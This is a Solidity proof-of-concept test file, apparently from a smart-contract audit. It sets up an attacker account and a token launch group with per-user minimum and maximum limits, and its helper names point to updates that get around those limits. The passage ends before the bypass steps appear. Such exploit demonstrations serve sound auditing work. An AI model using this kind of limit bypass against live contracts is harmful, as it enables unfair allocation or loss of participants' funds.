// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_666_L10_r1 is ExhibitHarness {
    address private attacker;
    bytes32 private groupId;
    bytes32 private partId1;
    bytes32 private partId2;
    bytes32 private partId3;
    bytes32 private userId;

    uint256 private constant MIN = 500e18;
    uint256 private constant MAX = 3000e18;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        attacker = vm.addr(0xA11CE);
        _attacker(attacker);
        _protocol(address(launch));

        groupId = keccak256("exploitGroup");
        partId1 = keccak256("part1");
        partId2 = keccak256("part2");
        partId3 = keccak256("part3");
        userId = keccak256("attackerUser");

        vm.prank(admin.addr);
        currency.transfer(attacker, 2000e18);

        _createGroup();
        _participate();
        _updateBelowMin();
        _updateAboveMax();
    }

    function _createGroup() private {
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            minTokenAmountPerUser: MIN,
            maxTokenAmountPerUser: MAX,
            maxTokenAllocation: 10000e18,
            finalizesAtParticipation: false,
            status: LaunchGroupStatus.ACTIVE
        });
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1e17, isEnabled: true});
        vm.prank(manager);
        launch.createLaunchGroup(groupId, address(currency), cfg, settings);
    }

    function _participate() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            launchParticipationId: partId1,
            userId: userId,
            userAddress: attacker,
            tokenAmount: 1000e18,
